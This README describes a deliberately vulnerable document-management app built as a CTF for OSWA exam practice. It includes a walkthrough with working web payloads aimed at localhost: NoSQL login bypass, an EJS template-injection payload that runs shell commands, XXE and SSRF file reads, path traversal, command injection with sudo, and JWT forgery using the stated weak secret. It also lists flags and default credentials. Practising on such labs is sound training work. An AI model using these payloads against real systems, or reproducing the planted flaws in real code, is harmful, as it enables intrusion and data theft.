# SecureDocs - CTF Challenge for OSWA Exam Preparation

A deliberately vulnerable document management system designed as a Capture The Flag (CTF) challenge for OffSec OSWA exam preparation. This challenge focuses on advanced web application vulnerabilities.

## ⚠️ WARNING

**This application contains intentional security vulnerabilities. NEVER deploy this on a public network or production environment!**

This is for **educational purposes only** and should only be run in isolated, controlled environments.

---

## 🎯 Challenge Objectives

SecureDocs is a CTF-style challenge with **two flags** to capture:

### 🏁 Flag 1: local.txt
**Objective:** Gain administrative access to the web application
- Exploit NoSQL injection in MongoDB queries
- OR manipulate JWT tokens (weak secret)
- Access the admin panel
- Retrieve the `local.txt` flag

**Flag:** `e7f8a9b0c1d2e3f4a5b6c7d8e9f0a1b2`

### 🏁 Flag 2: proof.txt
**Objective:** Achieve remote code execution and privilege escalation
- Exploit SSTI (Server-Side Template Injection)
- OR use XXE (XML External Entity) processing
- OR leverage SSRF (Server-Side Request Forgery)
- OR exploit command injection in admin API
- Escalate privileges using sudo misconfiguration
- Retrieve the `proof.txt` flag

**Flag:** `f9e8d7c6b5a4f3e2d1c0b9a8f7e6d5c4`

---

## 🚀 Quick Start

### Access the Application

After starting with `docker-compose up -d --build`:

```
http://localhost:8081
```

### Default Credentials

| Username | Password    | Role  |
|----------|-------------|-------|
| admin    | admin123    | admin |
| john     | password123 | user  |
| alice    | alice2023   | user  |

---

## 🔍 Vulnerability Categories

This application demonstrates advanced OSWA exam-relevant vulnerabilities:

### 1. **NoSQL Injection** (MongoDB)
- **Location:** `/login` endpoint
- **Vulnerability:** Direct object usage in MongoDB queries
- **Exploitation:** Bypass authentication using MongoDB query operators

**Example Payload (JSON):**
```json
{
  "username": {"$ne": null},
  "password": {"$ne": null}
}
```

**Example using curl:**
```bash
curl -X POST http://localhost:8081/login \
  -H "Content-Type: application/json" \
  -d '{"username":{"$ne":null},"password":{"$ne":null}}'
```

### 2. **JWT Token Manipulation**
- **Location:** Cookie-based authentication
- **Vulnerability:** Weak JWT secret (`weak_secret_123`)
- **Exploitation:** Forge JWT tokens or use algorithm confusion (HS256/none)

**Weak Secret:** `weak_secret_123`

**Tools:** jwt.io, jwt_tool, or custom scripts

### 3. **Server-Side Template Injection (SSTI)**
- **Location:** `/document/:id?template=` parameter
- **Vulnerability:** EJS template rendering with user input
- **Exploitation:** Execute arbitrary code via template injection

**Example Payload:**
```
/document/[ID]?template=<%= global.process.mainModule.require('child_process').execSync('whoami').toString() %>
```

### 4. **XML External Entity (XXE)**
- **Location:** `/api/parse-xml` endpoint
- **Vulnerability:** XML parser allows external entity processing
- **Exploitation:** Read local files via XXE

**Example Payload:**
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<data>&xxe;</data>
```

**Example using curl:**
```bash
curl -X POST http://localhost:8081/api/parse-xml \
  -H "Content-Type: application/xml" \
  -d '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///app/proof.txt">]><data>&xxe;</data>'
```

### 5. **Server-Side Request Forgery (SSRF)**
- **Location:** `/api/fetch?url=` parameter
- **Vulnerability:** No URL validation, allows internal requests
- **Exploitation:** Access internal services, read local files

**Example Payload:**
```bash
curl "http://localhost:8081/api/fetch?url=http://localhost:3000/admin"
curl "http://localhost:8081/api/fetch?url=file:///etc/passwd"
```

### 6. **Directory Traversal**
- **Location:** `/download?file=` parameter
- **Vulnerability:** No path sanitization
- **Exploitation:** Read arbitrary files from filesystem

**Example Payload:**
```bash
curl "http://localhost:8081/download?file=../proof.txt"
curl "http://localhost:8081/download?file=../../etc/passwd"
```

### 7. **Command Injection**
- **Location:** `/api/diagnostics?cmd=` endpoint (admin only)
- **Vulnerability:** User input passed directly to `exec()`
- **Exploitation:** Execute arbitrary system commands

**Example Payload:**
```bash
curl "http://localhost:8081/api/diagnostics?cmd=id; sudo cat /app/proof.txt" \
  --cookie "token=<admin_jwt_token>"
```

### 8. **Sudo Privilege Escalation**
- **Configuration:** Node user has NOPASSWD sudo access to read proof.txt
- **Exploitation:** Use command injection to execute `sudo cat /app/proof.txt`

---

## 🧪 CTF Challenge Walkthrough

### Phase 1: Gain Admin Access (Flag 1)

**Method 1: NoSQL Injection**
1. Intercept login request
2. Modify to JSON content-type
3. Use MongoDB operators to bypass authentication:
```bash
curl -X POST http://localhost:8081/login \
  -H "Content-Type: application/json" \
  -d '{"username":{"$ne":null},"password":{"$ne":null}}' \
  -c cookies.txt
```

**Method 2: JWT Token Forgery**
1. Obtain any valid JWT token
2. Decode at jwt.io
3. Change role to "admin"
4. Re-sign with weak secret: `weak_secret_123`
5. Replace cookie

### Phase 2: Capture Flag 1
```bash
curl http://localhost:8081/admin -b cookies.txt
```

### Phase 3: Achieve RCE (Flag 2)

**Method 1: SSTI (Server-Side Template Injection)**
1. Create a document
2. Access with SSTI payload:
```
http://localhost:8081/document/[ID]?template=<%= global.process.mainModule.require('child_process').execSync('sudo cat /app/proof.txt').toString() %>
```

**Method 2: XXE (XML External Entity)**
```bash
curl -X POST http://localhost:8081/api/parse-xml \
  -H "Content-Type: application/xml" \
  -b cookies.txt \
  -d '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///app/proof.txt">]><data>&xxe;</data>'
```

**Method 3: Command Injection via API**
```bash
curl "http://localhost:8081/api/diagnostics?cmd=sudo cat /app/proof.txt" \
  -b cookies.txt
```

**Method 4: Directory Traversal**
```bash
curl "http://localhost:8081/download?file=../proof.txt" \
  -b cookies.txt
```

---

## 🛠️ Development Commands

**Start SecureDocs (standalone):**
```bash
cd securedocs
docker-compose -f docker-compose-securedocs.yml up -d --build
```

**Start both CTF challenges:**
```bash
docker-compose up -d --build
```

**View logs:**
```bash
docker-compose logs securedocs-web
docker-compose logs securedocs-db
```

**Stop applications:**
```bash
docker-compose down
```

---

## 📚 Learning Objectives

After completing this CTF challenge, you should understand:
- NoSQL injection techniques in MongoDB
- JWT token security and manipulation
- Server-Side Template Injection (SSTI) exploitation
- XML External Entity (XXE) attacks
- Server-Side Request Forgery (SSRF)
- Directory traversal vulnerabilities
- Command injection and privilege escalation
- Chaining multiple vulnerabilities

---

## 🎓 OSWA Exam Relevance

This challenge covers the following OSWA exam topics:
- ✅ NoSQL Injection
- ✅ Server-Side Template Injection (SSTI)
- ✅ XML External Entity (XXE)
- ✅ Server-Side Request Forgery (SSRF)
- ✅ Directory Traversal
- ✅ Command Injection
- ✅ Weak Cryptographic Implementations

---

## ⚖️ Legal Disclaimer

The creators of SecureDocs are not responsible for any misuse of this application. This tool is intended solely for authorized security testing and educational purposes. Users must comply with all applicable laws and regulations.

**You are responsible for ensuring you have permission to test any systems.**

---

## 📞 Support

For educational purposes, refer to:
- OWASP documentation: https://owasp.org
- PortSwigger Web Security Academy: https://portswigger.net/web-security
- OWASP NoSQL Injection: https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/05.6-Testing_for_NoSQL_Injection
- SSTI Resources: https://portswigger.net/research/server-side-template-injection

Happy (ethical) hacking! 🎯
